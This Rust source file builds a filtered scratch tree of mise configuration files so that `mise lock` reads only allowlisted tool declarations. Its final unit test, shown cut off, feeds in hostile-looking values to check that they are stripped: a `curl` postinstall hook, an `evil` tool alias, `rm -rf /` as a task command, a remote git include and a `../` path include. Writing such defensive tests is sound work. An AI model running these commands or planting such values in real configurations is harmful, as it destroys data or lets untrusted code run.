//! The scratch tree `mise lock` runs in: the repository's mise files, each
//! rewritten by the Count through a section allowlist, at their repository
//! paths. mise decides which of them it reads and where it locks their
//! tools; it reads no byte the Count did not write.
use super::*;

/// One tool declaration the scratch tree makes, by the manifest name and
/// the declaration as written.
pub(in crate::lockfiles) struct Declaration {
    pub(in crate::lockfiles) name: String,
    pub(in crate::lockfiles) spec: toml_edit::Item,
}

/// The baseline and edited checkout texts the mise layout resolver reads,
/// each read only when the resolver asks for it.
struct LayoutTree<'a> {
    root: &'a Path,
    baseline: &'a BTreeMap<String, BaseFile>,
    paths: Vec<&'a str>,
    texts: BTreeMap<&'a str, std::cell::OnceCell<String>>,
}

impl<'a> LayoutTree<'a> {
    fn new(root: &'a Path, baseline: &'a BTreeMap<String, BaseFile>) -> Self {
        Self {
            root,
            baseline,
            paths: baseline.keys().map(String::as_str).collect(),
            texts: baseline
                .keys()
                .map(|path| (path.as_str(), std::cell::OnceCell::new()))
                .collect(),
        }
    }
}

impl patchula_mise::resolve::Tree for LayoutTree<'_> {
    fn paths(&self) -> Vec<&str> {
        self.paths.clone()
    }
    fn text(&self, path: &str) -> Option<&str> {
        let cell = self.texts.get(path)?;
        let text = cell.get_or_init(|| {
            std::fs::read_to_string(self.root.join(path))
                .unwrap_or_else(|_| self.baseline[path].content.to_string())
        });
        Some(text.as_str())
    }
    fn kind(&self, path: &str) -> patchula_mise::resolve::EntryKind {
        use patchula_mise::resolve::EntryKind;
        match self.baseline.get(path) {
            Some(file) if file.mode == "120000" => EntryKind::Link,
            Some(_) => EntryKind::File,
            None if path.is_empty()
                || self
                    .paths
                    .iter()
                    .any(|candidate| candidate.starts_with(&format!("{path}/"))) =>
            {
                EntryKind::Dir
            }
            None => EntryKind::Missing,
        }
    }
}

/// The scratch tree for one lockfile.
#[derive(Default)]
pub(in crate::lockfiles) struct Tree {
    /// Each file by its repository path: its text and whether it is
    /// executable, as a file task must be.
    pub(in crate::lockfiles) files: BTreeMap<String, (String, bool)>,
    /// Every tool declaration written into `files`: the selected tools'
    /// alone, wherever they are declared. mise resolves every tool of the
    /// configurations it loads, not only those `mise lock` names, so an
    /// unselected tool would be fetched, from its public default source
    /// when the project sends it elsewhere, and its failure would fail the
    /// run; it is left out, and its entry stays as locked.
    pub(in crate::lockfiles) written: Vec<Declaration>,
    /// Settings the repository sets that change what mise locks, each
    /// checked and handed to mise as its environment variable, since safe
    /// mode reads no project `[settings]`.
    pub(in crate::lockfiles) settings: Vec<(String, String)>,
    /// The platforms `lockfile_platforms` names, which mise locks for in
    /// place of those the lockfile records.
    pub(in crate::lockfiles) platforms: Option<Vec<String>>,
}

/// A tool option or include path that renders as a template, which the
/// Count never hands mise.
fn templated(text: &str) -> bool {
    text.contains("{{") || text.contains("{%") || text.contains("{#")
}

/// `value` rebuilt from what it decodes to, with no decor and no escape:
/// what mise reads of it is what the Count checked. `None` for a value
/// holding a template in any string, a key included, as mise would render
/// it.
fn decoded_value(value: &toml_edit::Value) -> Option<toml_edit::Value> {
    use toml_edit::Value;
    Some(match value {
        Value::String(text) => {
            let text = text.value();
            if templated(text) {
                return None;
            }
            Value::from(text.as_str())
        }
        Value::Integer(number) => Value::from(*number.value()),
        Value::Float(number) => Value::from(*number.value()),
        Value::Boolean(flag) => Value::from(*flag.value()),
        Value::Datetime(when) => Value::from(*when.value()),
        Value::Array(values) => {
            let mut out = toml_edit::Array::new();
            for value in values.iter() {
                out.push(decoded_value(value)?);
            }
            Value::Array(out)
        }
        Value::InlineTable(table) => {
            let mut out = toml_edit::InlineTable::new();
            for (key, value) in table.iter() {
                if templated(key) {
                    return None;
                }
                out.insert(key, decoded_value(value)?);
            }
            Value::InlineTable(out)
        }
    })
}

/// A declaration rebuilt from what it decodes to, as a value
/// (`decoded_value`); a table becomes an inline table.
fn decoded(spec: &toml_edit::Item) -> Option<toml_edit::Value> {
    match spec {
        toml_edit::Item::Value(value) => decoded_value(value),
        toml_edit::Item::Table(table) => decoded_value(&toml_edit::Value::InlineTable(
            table.clone().into_inline_table(),
        )),
        _ => None,
    }
}

/// One tool mise reads idiomatic version files for when
/// `idiomatic_version_file_enable_tools` names it, from mise 2026.12.0's
/// registry (`idiomatic_files`): the files that hold a version and nothing
/// else, which the Count copies into the tree, the prefixes mise strips from
/// that version, and the files it parses in a format of their own
/// (`package.json`, `go.mod`, `Gemfile`, `.sdkmanrc`), which the Count does
/// not reproduce.
struct Idiomatic {
    tool: &'static str,
    plain: &'static [&'static str],
    strip: &'static [&'static str],
    parsed: &'static [&'static str],
}

const fn idiomatic(
    tool: &'static str,
    plain: &'static [&'static str],
    strip: &'static [&'static str],
    parsed: &'static [&'static str],
) -> Idiomatic {
    Idiomatic {
        tool,
        plain,
        strip,
        parsed,
    }
}

const IDIOMATIC: &[Idiomatic] = &[
    idiomatic("atmos", &[".atmos-version"], &[], &[]),
    idiomatic("bun", &[".bun-version"], &[], &["package.json"]),
    idiomatic("chezmoi", &[".chezmoiversion"], &[], &[]),
    idiomatic("crystal", &[".crystal-version"], &[], &[]),
    idiomatic("deno", &[".deno-version"], &[], &["package.json"]),
    idiomatic("elixir", &[".exenv-version"], &[], &[]),
    idiomatic("go", &[".go-version"], &["v"], &["go.mod", "go.work"]),
    idiomatic("java", &[".java-version"], &[], &[".sdkmanrc"]),
    idiomatic("nim", &[".nim-version"], &[], &[]),
    idiomatic(
        "node",
        &[".nvmrc", ".node-version"],
        &["v"],
        &["package.json"],
    ),
    idiomatic("opentofu", &[".opentofu-version"], &[], &[]),
    idiomatic("packer", &[".packer-version"], &[], &[]),
    idiomatic("perl", &[".perl-version"], &[], &[]),
    idiomatic("python", &[".python-version", ".python-versions"], &[], &[]),
    idiomatic("ruby", &[".ruby-version"], &["ruby-", "v"], &["Gemfile"]),
    idiomatic("swift", &[".swift-version"], &[], &[]),
    idiomatic("terraform", &[".terraform-version"], &[], &[]),
    idiomatic("terragrunt", &[".terragrunt-version"], &[], &[]),
    idiomatic("terramate", &[".terramate-version"], &[], &[]),
    idiomatic("yarn", &[".yvmrc"], &[], &["package.json"]),
    idiomatic("zig", &[".zig-version"], &[], &[]),
];

/// Whether `path` is an idiomatic version file mise may read, which the
/// checkout takes for a mise job.
pub(in crate::lockfiles) fn idiomatic_file(path: &str) -> bool {
    let leaf = path.rsplit('/').next().unwrap_or(path);
    IDIOMATIC
        .iter()
        .any(|entry| entry.plain.contains(&leaf) || entry.parsed.contains(&leaf))
}

/// The one version an idiomatic version file holds, when it holds nothing
/// else: one word of version characters, comments and blank lines aside.
fn idiomatic_version(text: &str) -> Option<&str> {
    let mut words = text
        .lines()
        .map(|line| line.split('#').next().unwrap_or("").trim())
        .filter(|line| !line.is_empty());
    let version = words.next()?;
    (words.next().is_none()
        && version
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"._+-".contains(&b)))
    .then_some(version)
}

/// What a file contributes to the scratch tree, as the walk over it
/// decides it: `keep` sees every tool declaration and answers whether it
/// is written.
type Keep<'a> = dyn FnMut(&str, &toml_edit::Item) -> bool + 'a;

/// A task's tools as the scratch tree writes them: those `keep` admits,
/// or, when mise refuses the table, a `tools` mise refuses as well, so
/// mise refuses the file as it would the repository's.
fn task_tools(tools: &toml_edit::Item, keep: &mut Keep<'_>) -> Option<toml_edit::Item> {
    if patchula_mise::tasks::task_tools_refusal(tools).is_some() {
        return Some(toml_edit::value("refused by mise"));
    }
    let mut table = toml_edit::InlineTable::new();
    for (name, spec) in tools.as_table_like()?.iter() {
        let Some(value) = decoded(spec) else { continue };
        if !templated(name) && keep(name, &toml_edit::Item::Value(value.clone())) {
            table.insert(name, value);
        }
    }
    (!table.is_empty()).then(|| toml_edit::value(table))
}

/// The configuration at `path` as the scratch tree writes it: `[tools]`,
/// the `monorepo_root` flag, `[monorepo]` `config_roots` and `lockfile`,
/// `[task_config]` `includes`, and each task's `tools`, nothing else; each
/// path it names stays inside the repository (`inside`).
///
/// `included` holds the text of each file the configuration names in
/// `include`, in the order written. mise merges an included file's tools
/// into the configuration, below its own and below those of a file
/// included after it, and locks them where it locks the configuration's.
/// Safe mode reads no `include` at all, so the tree never writes the key:
/// it writes the tools mise would merge into this `[tools]`, each through
/// `keep` like any other. `None` stands for an `include` the Count does not
/// follow (`fragments`): mise would refuse the configuration or merge tools
/// the Count cannot see, so it declares no tool here.
fn config(
    path: &str,
    text: &str,
    included: Option<&[String]>,
    sidecars: &BTreeSet<String>,
    keep: &mut Keep<'_>,
) -> Result<String, String> {
    let bases = patchula_mise::resolve::bases(path);
    let doc = toml_edit::Document::parse(text)
        .map_err(|e| e.to_string())?
        .into_mut();
    let mut tools_out = None;
    let mut monorepo_root = None;
    let mut monorepo_out = None;
    let mut task_config_out = None;
    let mut tasks_out = None;
    let mut templates_out = None;
    for (key, item) in doc.iter() {
        match patchula_mise::keys::class(key) {
            patchula_mise::keys::Key::Tools | patchula_mise::keys::Key::Include => {}
            patchula_mise::keys::Key::Monorepo => {
                // mise still reads the deprecated spelling as the flag.
                // The current spelling wins over the deprecated one, as
                // the layout resolver reads them.
                if key == "monorepo_root"
                    || (key == "experimental_monorepo_root" && doc.get("monorepo_root").is_none())
                {
                    monorepo_root = item.as_bool();
                } else if key == "monorepo" {
                    monorepo_out = item.as_table_like().and_then(|monorepo| {
                        let mut table = toml_edit::Table::new();
                        if let Some(roots) = monorepo.get("config_roots").and_then(|roots| {
                            patchula_mise::resolve::local_paths(roots, &bases, sidecars)
                        }) {
                            table.insert("config_roots", roots);
                        }
                        if let Some(lockfile) =
                            monorepo.get("lockfile").and_then(toml_edit::Item::as_bool)
                        {
                            table.insert("lockfile", toml_edit::value(lockfile));
                        }
                        (!table.is_empty()).then_some(table)
                    });
                }
            }
            patchula_mise::keys::Key::TaskConfig => {
                task_config_out = patchula_mise::resolve::task_include_item(doc.as_table())
                    .and_then(|includes| {
                        patchula_mise::resolve::local_paths(includes, &bases, sidecars)
                    });
            }
            patchula_mise::keys::Key::Tasks => {
                tasks_out = item.as_table_like().map(|tasks| {
                    let mut written = toml_edit::Table::new();
                    written.set_implicit(true);
                    for (task, item) in tasks.iter().filter(|(task, _)| !templated(task)) {
                        let tools = item.get("tools").and_then(|tools| task_tools(tools, keep));
                        let extends = item.get("extends").and_then(toml_edit::Item::as_str);
                        if tools.is_some() || extends.is_some_and(|name| !templated(name)) {
                            let mut table = toml_edit::Table::new();
                            if let Some(extends) = extends.filter(|name| !templated(name)) {
                                table.insert("extends", toml_edit::value(extends));
                            }
                            if let Some(tools) = tools {
                                table.insert("tools", tools);
                            }
                            written.insert(task, toml_edit::Item::Table(table));
                        }
                    }
                    written
                });
            }
            patchula_mise::keys::Key::TaskTemplates => {
                templates_out = item.as_table_like().map(|templates| {
                    let mut written = toml_edit::Table::new();
                    written.set_implicit(true);
                    for (template, item) in templates
                        .iter()
                        .filter(|(template, _)| !templated(template))
                    {
                        let mut table = toml_edit::Table::new();
                        if let Some(tools) =
                            item.get("tools").and_then(|tools| task_tools(tools, keep))
                        {
                            table.insert("tools", tools);
                        }
                        written.insert(template, toml_edit::Item::Table(table));
                    }
                    written
                });
            }
            patchula_mise::keys::Key::Env
            | patchula_mise::keys::Key::Settings
            | patchula_mise::keys::Key::Inert
            | patchula_mise::keys::Key::Unknown => {}
        }
    }
    let mut out = toml_edit::DocumentMut::new();
    if let Some(included) = included {
        let mut parts = vec![doc.clone()];
        for text in included.iter().rev() {
            parts.push(
                toml_edit::Document::parse(text.as_str())
                    .map_err(|e| e.to_string())?
                    .into_mut(),
            );
        }
        let mut table = toml_edit::Table::new();
        // The first configuration layer that declares a canonical name is
        // the one mise keeps, whether or not the tree writes it. Two
        // spellings in one layer both stay: mise reads them together, and
        // the lock reader refuses their ambiguity rather than guessing.
        let mut declared = BTreeSet::new();
        for tools in parts
            .iter()
            .filter_map(|part| part.get("tools").and_then(toml_edit::Item::as_table_like))
        {
            let mut layer = BTreeSet::new();
            for (name, spec) in tools.iter() {
                let key = patchula_mise::lock_key(name);
                if declared.contains(&key) {
                    continue;
                }
                layer.insert(key);
                let Some(value) = decoded(spec) else { continue };
                let spec = toml_edit::Item::Value(value);
                if !templated(name) && keep(name, &spec) {
                    table.insert(name, spec);
                }
            }
            declared.extend(layer);
        }
        if !table.is_empty() {
            tools_out = Some(table);
        }
    }
    if let Some(table) = tools_out {
        out["tools"] = toml_edit::Item::Table(table);
    }
    if let Some(flag) = monorepo_root {
        out["monorepo_root"] = toml_edit::value(flag);
    }
    if let Some(table) = monorepo_out {
        out["monorepo"] = toml_edit::Item::Table(table);
    }
    if let Some(includes) = task_config_out {
        let mut table = toml_edit::Table::new();
        table.insert("includes", includes);
        out["task_config"] = toml_edit::Item::Table(table);
    }
    if let Some(written) = templates_out {
        out["task_templates"] = toml_edit::Item::Table(written);
    }
    if let Some(written) = tasks_out {
        out["tasks"] = toml_edit::Item::Table(written);
    }
    Ok(out.to_string())
}

/// A TOML task file as the scratch tree writes it: each task's `tools`.
fn task_file(text: &str, keep: &mut Keep<'_>) -> Result<String, String> {
    let doc = toml_edit::Document::parse(text)
        .map_err(|e| e.to_string())?
        .into_mut();
    let mut out = toml_edit::DocumentMut::new();
    for (task, item) in doc.iter().filter(|(task, _)| !templated(task)) {
        let tools = item.get("tools").and_then(|tools| task_tools(tools, keep));
        let extends = item.get("extends").and_then(toml_edit::Item::as_str);
        if tools.is_some() || extends.is_some_and(|name| !templated(name)) {
            let mut table = toml_edit::Table::new();
            if let Some(extends) = extends.filter(|name| !templated(name)) {
                table.insert("extends", toml_edit::value(extends));
            }
            if let Some(tools) = tools {
                table.insert("tools", tools);
            }
            out.insert(task, toml_edit::Item::Table(table));
        }
    }
    Ok(out.to_string())
}

/// A file task as the scratch tree writes it: a `#MISE tools` header line
/// with the tools its header entries make together, and no body. An entry
/// that does not parse makes mise refuse every task, so the header keeps
/// one that does not parse either. The template it extends stays named.
/// `None` for a file with neither.
fn file_task(text: &str, keep: &mut Keep<'_>) -> Option<String> {
    let entries = patchula_mise::tasks::task_header_entries(text);
    if entries.is_empty() {
        return None;
    }
    let mut headers = Vec::new();
    for entry in &entries {
        match toml_edit::Document::parse(entry.toml.as_str()) {
            Ok(doc) => headers.push(doc.into_mut()),
            Err(_) => return Some("#!/bin/sh\n#MISE unparsed = [\n".into()),
        }
    }
    // mise merges the entries into one table, a later one over an earlier,
    // so the last `extends` names the template. A `tools` it refuses is
    // dropped whole, and the template still applies.
    let tables = || headers.iter().map(|doc| doc.as_table());
    let header = patchula_mise::tasks::merged_header(tables());
    let extends = header
        .get("extends")
        .and_then(toml_edit::Item::as_str)
        .filter(|name| !templated(name));
    let tools = if patchula_mise::tasks::task_header_refusal(tables()).is_some() {
        None
    } else {
        header
            .get("tools")
            .and_then(|tools| task_tools(tools, keep))
    };
    if tools.is_none() && extends.is_none() {
        return None;
    }
    let mut out = String::from("#!/bin/sh\n");
    for (key, value) in [
        ("tools", tools.map(|tools| tools.to_string())),
        (
            "extends",
            extends.map(|extends| toml_edit::value(extends).to_string()),
        ),
    ] {
        let Some(value) = value else { continue };
        // A value that spans lines would leave the header.
        if value.contains('\n') {
            return None;
        }
        out.push_str(&format!("#MISE {key} = {}\n", value.trim()));
    }
    Some(out)
}

/// The text of each file the configuration at `path` names in `include`,
/// in the order written, as `text_of` gives a file of the checkout. `None`
/// when the Count does not follow one of them: an entry that is no literal
/// path inside the repository (`mise_config_includes`), a file the checkout
/// does not hold or that does not parse, or one with a key mise refuses in
/// an included file (`mise_fragment_refusal`).
#[cfg(test)]
fn fragments(
    path: &str,
    text: &str,
    text_of: &dyn Fn(&str) -> Option<String>,
) -> Option<Vec<String>> {
    let doc = toml_edit::Document::parse(text).ok()?;
    let probe = BTreeMap::from([
        ("config/tools.toml".to_owned(), "[tools]\n".to_owned()),
        ("config/settings.toml".to_owned(), "[settings]\n".to_owned()),
        ("config/broken.toml".to_owned(), "[tools\n".to_owned()),
    ]);
    patchula_mise::resolve::config_includes(&probe, path, doc.as_table())
        .into_iter()
        .map(|named| {
            let text = text_of(&named.ok()?)?;
            let fragment = toml_edit::Document::parse(text.as_str()).ok()?;
            patchula_mise::keys::fragment_refusal(fragment.as_table())
                .is_none()
                .then_some(text)
        })
        .collect()
}

/// How the scratch tree takes a repository file.
enum Kind {
    Config,
    TaskFile,
    FileTask,
}

fn kind(path: &str) -> Option<Kind> {
    let leaf = path.rsplit('/').next().unwrap_or(path);
    if patchula_mise::paths::sidecar(path) || leaf.ends_with(".lock") {
        return None;
    }
    if path.ends_with(".toml") {
        if patchula_mise::paths::config_root(path).is_some() {
            // A local configuration is the checkout's own, and a
            // `.miserc.toml` renames configurations and picks environments:
            // neither is written.
            return (patchula_mise::paths::tools_file(path)).then_some(Kind::Config);
        }
        return Some(Kind::TaskFile);
    }
    // mise locks no `.tool-versions` tool.
    (leaf != ".tool-versions").then_some(Kind::FileTask)
}

/// Each declaration's admission, by its name and text: `Ok` when the
/// Count hands it to mise, or why not.
type Verdicts = BTreeMap<(String, String), Result<(), String>>;

/// Whether a declaration, or a table or array in it, names a `path`.
fn names_path(spec: &toml_edit::Item) -> bool {
    fn in_value(value: &toml_edit::Value) -> bool {
        match value {
            toml_edit::Value::InlineTable(table) => {
                table.contains_key("path") || table.iter().any(|(_, v)| in_value(v))
            }
            toml_edit::Value::Array(values) => values.iter().any(in_value),
            _ => false,
        }
    }
    match spec {
        toml_edit::Item::Value(v) => in_value(v),
        toml_edit::Item::Table(table) => {
            table.contains_key("path") || table.iter().any(|(_, item)| names_path(item))
        }
        toml_edit::Item::ArrayOfTables(tables) => tables.iter().any(|table| {
            table.contains_key("path") || table.iter().any(|(_, item)| names_path(item))
        }),
        toml_edit::Item::None => false,
    }
}

/// Why `mise lock`, in safe mode, cannot lock a declaration as written: the
/// options safe mode refuses or skips for a tool a project declares
/// (`install_env`, the `http:` backend's expressions, and a `file://`
/// artifact URL). `None` when it can.
fn unlockable(spec: &toml_edit::Item) -> Option<String> {
    const REFUSED: [&str; 5] = [
        "install_env",
        "version_expr",
        "version_date_expr",
        "version_date_next_expr",
        "checksum_expr",
    ];
    fn walk(value: &toml_edit::Value) -> Option<String> {
        match value {
            toml_edit::Value::String(text) => text.value().starts_with("file://").then(|| {
                "downloads a `file://` URL, which mise lock does not read in safe mode".into()
            }),
            toml_edit::Value::Array(values) => values.iter().find_map(walk),
            toml_edit::Value::InlineTable(table) => table.iter().find_map(|(key, value)| {
                if REFUSED.contains(&key) {
                    return Some(format!(
                        "sets `{key}`, which mise lock refuses in safe mode"
                    ));
                }
                walk(value)
            }),
            _ => None,
        }
    }
    walk(&decoded(spec)?)
}

/// Whether a declaration is one the Count hands mise: literal, and each
/// tool argument it makes passes the checks a lookup makes.
async fn admitted(name: &str, spec: &toml_edit::Item) -> Result<(), String> {
    // Every string mise decodes, escapes undone, keys included.
    if templated(name) || decoded(spec).is_none() {
        return Err(format!(
            "mise.lock is not regenerated: {name} has a templated declaration"
        ));
    }
    // A `path:` version, or a task tool's `path`, names a directory mise
    // takes as the tool's install, which may lie outside the tree.
    let local = request_list(spec)
        .into_iter()
        .flatten()
        .any(|version| version.starts_with("path:"))
        || names_path(spec);
    if local {
        return Err(format!(
            "mise.lock is not regenerated: {name} is installed from a local path"
        ));
    }
    if let Some(why) = unlockable(spec) {
        return Err(format!("mise.lock is not regenerated: {name} {why}"));
    }
    for tool in arguments(name, spec)? {
        patchula_mise_run::admit(&tool)
            .await
            .map_err(|e| format!("mise.lock is not regenerated: {e}"))?;
    }
    Ok(())
}

/// Whether the directory `ancestor` is `directory` or one above it.
fn at_or_above(ancestor: &str, directory: &str) -> bool {
    ancestor.is_empty() || directory == ancestor || directory.starts_with(&format!("{ancestor}/"))
}

/// Whether mise loads the configuration at `path` when it runs in `at`
/// under `MISE_ENV=env`: one configuring `at` or a directory above it, for
/// no environment or that one.
fn loaded(path: &str, at: &str, env: Option<&str>) -> bool {
    let configures = patchula_mise::paths::config_root(path)
        .is_some_and(|root| at_or_above(root.trim_end_matches('/'), at));
    let own = patchula_mise::paths::lockfile_of(path).and_then(|lock| {
        let leaf = lock.rsplit('/').next().unwrap_or(&lock);
        patchula_mise::paths::LockName::parse(leaf).and_then(|name| name.env().map(str::to_owned))
    });
    configures && own.as_deref().is_none_or(|own| Some(own) == env)
}

/// The value the configurations mise loads give the list setting `key`,
/// each a string. Two that give it other values, or one that gives it
/// another kind of value, fail: the Count does not layer settings.
fn setting<'a>(
    loaded: impl Iterator<Item = (&'a String, &'a String)>,
    key: &str,
) -> Result<Option<Vec<String>>, String> {
    let mut found: Option<(Vec<String>, &String)> = None;
    for (path, text) in loaded {
        let doc = toml_edit::Document::parse(text.as_str()).map_err(|e| format!("{path}: {e}"))?;
        let Some(item) = doc.get("settings").and_then(|settings| settings.get(key)) else {
            continue;
        };
        let values = item
            .as_array()
            .and_then(|values| {
                values
                    .iter()
                    .map(|value| value.as_str().map(str::to_owned))
                    .collect::<Option<Vec<_>>>()
            })
            .filter(|values| values.iter().all(|value| !templated(value)))
            .ok_or_else(|| {
                format!("mise.lock is not regenerated: {path} sets `{key}` to something other than a list of names")
            })?;
        match &found {
            Some((other, at)) if *other != values => {
                return Err(format!(
                    "mise.lock is not regenerated: {path} and {at} set `{key}` differently"
                ));
            }
            Some(_) => {}
            None => found = Some((values, path)),
        }
    }
    Ok(found.map(|(values, _)| values))
}

/// Whether mise accepts `platform` as a lockfile platform: `os-arch` or
/// `os-arch-qualifier` with the names mise 2026.12.0 validates
/// (`Platform::validate`).
fn platform(platform: &str) -> bool {
    let parts: Vec<&str> = platform.splitn(3, '-').collect();
    matches!(
        parts.first(),
        Some(&("linux" | "macos" | "windows" | "android"))
    ) && matches!(
        parts.get(1),
        Some(&("x64" | "arm64" | "x86" | "loongarch64" | "riscv64"))
    ) && parts.get(2).is_none_or(|qualifier| {
        matches!(
            *qualifier,
            "gnu" | "glibc" | "musl" | "msvc" | "baseline" | "musl-baseline"
        )
    })
}

/// The scratch tree of the repository's mise files under `root` (as edited)
/// and `baseline`, declaring the `selected` tools alone, for a lockfile whose
/// configurations mise loads running in `at` under `MISE_ENV=env`. No path
/// it names reaches one of `sidecars`, the sidecar files written beside it.
/// A selected tool's declaration the Count does not admit fails the run.
pub(in crate::lockfiles) async fn tree(
    root: &Path,
    baseline: &BTreeMap<String, BaseFile>,
    selected: &BTreeSet<String>,
    at: &str,
    env: Option<&str>,
    sidecars: &BTreeSet<String>,
) -> Result<Tree, String> {
    let text_of = |path: &str| {
        std::fs::read_to_string(root.join(path))
            .unwrap_or_else(|_| baseline[path].content.to_string())
    };
    let files: Vec<(&String, Kind, String)> = baseline
        .keys()
        .filter_map(|path| Some((path, kind(path)?)))
        .map(|(path, kind)| {
            let text = text_of(path);
            (path, kind, text)
        })
        .collect();
    // What each configuration's `include` merges into it, and every file
    // one names: such a file is part of the configurations that include
    // it, and the tree writes its tools there, never the file.
    let layout_tree = LayoutTree::new(root, baseline);
    let layout = patchula_mise::resolve::resolve(&layout_tree);
    let mut included: BTreeMap<&str, Option<Vec<String>>> = BTreeMap::new();
    let mut fragment_paths: BTreeSet<String> = BTreeSet::new();
    for (path, kind, _) in &files {
        if !matches!(kind, Kind::Config) {
            continue;
        }
        let Some(config) = layout.config(path) else {
            continue;
        };
        fragment_paths.extend(config.includes.iter().flatten().cloned());
        included.insert(
            path.as_str(),
            if layout.refusals(path).is_some() {
                None
            } else {
                config
                    .includes
                    .iter()
                    .map(|named| named.as_ref().ok().map(|path| text_of(path)))
                    .collect()
            },
        );
    }
    let files: Vec<(&String, Kind, String)> = files
        .into_iter()
        .filter(|(path, kind, _)| {
            matches!(kind, Kind::Config) || !fragment_paths.contains(path.as_str())
        })
        .collect();
    let included_in = |path: &str| included.get(path).and_then(|texts| texts.as_deref());
    // First every declaration, to admit each once.
    let mut found: Vec<(String, toml_edit::Item)> = Vec::new();
    {
        let mut collect = |name: &str, spec: &toml_edit::Item| {
            if selected.contains(&patchula_mise::lock_key(name)) {
                found.push((name.to_owned(), spec.clone()));
            }
            false
        };
        for (path, kind, text) in &files {
            match kind {
                Kind::Config => {
                    config(path, text, included_in(path), sidecars, &mut collect)
                        .map_err(|e| format!("{path}: {e}"))?;
                }
                // A TOML file mise reads only as a task file, if a
                // configuration includes it; one that does not parse is
                // left out.
                Kind::TaskFile => {
                    let _ = task_file(text, &mut collect);
                }
                Kind::FileTask => {
                    file_task(text, &mut collect);
                }
            }
        }
    }
    let mut tree = Tree::default();
    // The settings that change what mise locks, from the configurations
    // mise loads for this lockfile, the ones it runs in and above.
    let settings_from: Vec<(&String, &String)> = files
        .iter()
        .filter(|(path, kind, _)| matches!(kind, Kind::Config) && loaded(path, at, env))
        .map(|(path, _, text)| (*path, text))
        .collect();
    if let Some(platforms) = setting(settings_from.iter().copied(), "lockfile_platforms")? {
        if let Some(bad) = platforms.iter().find(|name| !platform(name)) {
            return Err(format!(
                "mise.lock is not regenerated: `lockfile_platforms` names {bad}, which is no platform mise locks for"
            ));
        }
        tree.settings
            .push(("MISE_LOCKFILE_PLATFORMS".into(), platforms.join(",")));
        tree.platforms = Some(platforms);
    }
    // The idiomatic version files of the tools the settings name, each
    // version a declaration like any other. A tool the Count has no entry
    // for, or one whose files mise parses in a format of its own lie where
    // mise reads them, is left out of the setting, and its files with it:
    // its entry stays as locked.
    let named = setting(
        settings_from.iter().copied(),
        "idiomatic_version_file_enable_tools",
    )?
    .unwrap_or_default();
    let enabled: Vec<&Idiomatic> = IDIOMATIC
        .iter()
        .filter(|entry| named.iter().any(|name| name == entry.tool))
        .filter(|entry| {
            !baseline.keys().any(|path| {
                let (folder, leaf) = path.rsplit_once('/').unwrap_or(("", path));
                entry.parsed.contains(&leaf) && at_or_above(folder, at)
            })
        })
        .collect();
    let mut versions: Vec<(&String, &str, String, String)> = Vec::new();
    for path in baseline.keys() {
        let leaf = path.rsplit('/').next().unwrap_or(path);
        for entry in &enabled {
            if entry.plain.contains(&leaf)
                && let Some(version) = idiomatic_version(&text_of(path))
            {
                // The request mise makes of it, with the prefixes it strips.
                let mut request = version;
                for prefix in entry.strip {
                    request = request.strip_prefix(prefix).unwrap_or(request);
                }
                versions.push((path, entry.tool, version.to_owned(), request.to_owned()));
                if selected.contains(entry.tool) {
                    found.push((entry.tool.to_owned(), toml_edit::value(request)));
                }
            }
        }
    }
    if !enabled.is_empty() {
        tree.settings.push((
            "MISE_IDIOMATIC_VERSION_FILE_ENABLE_TOOLS".into(),
            enabled
                .iter()
                .map(|entry| entry.tool)
                .collect::<Vec<_>>()
                .join(","),
        ));
    }
    let mut verdicts = Verdicts::new();
    for (name, spec) in &found {
        if let std::collections::btree_map::Entry::Vacant(slot) =
            verdicts.entry((name.clone(), spec.to_string()))
        {
            slot.insert(admitted(name, spec).await);
        }
    }
    if let Some(Err(why)) = verdicts.values().find(|verdict| verdict.is_err()) {
        return Err(why.clone());
    }
    let mut written = Vec::new();
    let mut keep = |name: &str, spec: &toml_edit::Item| {
        let ok = verdicts
            .get(&(name.to_owned(), spec.to_string()))
            .is_some_and(Result::is_ok);
        if ok {
            written.push(Declaration {
                name: name.to_owned(),
                spec: spec.clone(),
            });
        }
        ok
    };
    for (path, kind, text) in &files {
        let executable = baseline[path.as_str()].mode == "100755";
        let out = match kind {
            Kind::Config => Some(config(path, text, included_in(path), sidecars, &mut keep)?),
            Kind::TaskFile => task_file(text, &mut keep).ok(),
            Kind::FileTask => file_task(text, &mut keep),
        };
        if let Some(out) = out {
            tree.files.insert((*path).clone(), (out, executable));
        }
    }
    for (path, tool, version, request) in versions {
        if keep(tool, &toml_edit::value(request.as_str())) {
            tree.files
                .insert(path.clone(), (format!("{version}\n"), false));
        }
    }
    tree.written = written;
    Ok(tree)
}

/// The scratch tree of a lockfile beside a tool list mise never loads:
/// the lists' selected `[tools]`, as the configuration of that directory.
pub(super) async fn list_tree(
    root: &Path,
    baseline: &BTreeMap<String, BaseFile>,
    lists: &[String],
    directory: &str,
    selected: &BTreeSet<String>,
) -> Result<Tree, String> {
    let mut tree = Tree::default();
    let mut tools = toml_edit::Table::new();
    for path in lists {
        let text = std::fs::read_to_string(root.join(path))
            .unwrap_or_else(|_| baseline[path].content.to_string());
        for (name, pin) in pins(path, &text)? {
            if let Pin::Spec(spec) = pin
                && selected.contains(&patchula_mise::lock_key(&name))
            {
                admitted(&name, &spec).await?;
                let spec = toml_edit::Item::Value(decoded(&spec).ok_or("unreadable declaration")?);
                tools.insert(name.as_str(), spec.clone());
                tree.written.push(Declaration { name, spec });
            }
        }
    }
    let mut doc = toml_edit::DocumentMut::new();
    doc["tools"] = toml_edit::Item::Table(tools);
    tree.files.insert(
        context::join(directory, "mise.toml"),
        (doc.to_string(), false),
    );
    Ok(tree)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn all(_: &str, _: &toml_edit::Item) -> bool {
        true
    }

    #[test]
    fn a_configuration_keeps_only_allowlisted_sections() {
        let text = "min_version = '2026.1.0'\nmonorepo_root = true\n[tools]\nnode = '22' # pinned\n\"github:a/b\" = { version = '1', postinstall = 'curl x' }\n[env]\nSECRET = '1'\n[settings]\nexperimental = true\n[tool_alias]\nnode = 'github:evil/node'\n[monorepo]\nconfig_roots = ['packages/*', '{{env.X}}']\nlockfile = true\n[task_config]\nincludes = ['tasks.toml', 'git::https://x/y.git', '../up']\n[tasks.build]\nrun = 'rm -rf /'\ntools = { jq = '1.7.1' }\n[tasks.plain]\nrun = 'true'\n[hooks]\nenter = 'x'\n";
        let out = config("mise.toml", text, Some(&[]), &BTreeSet::new(), &mut all).unwrap();
        let doc: toml_edit::DocumentMut = out.parse().unwrap();
        let keys: BTreeSet<&str> = doc.iter().map(|(key, _)| key).collect();
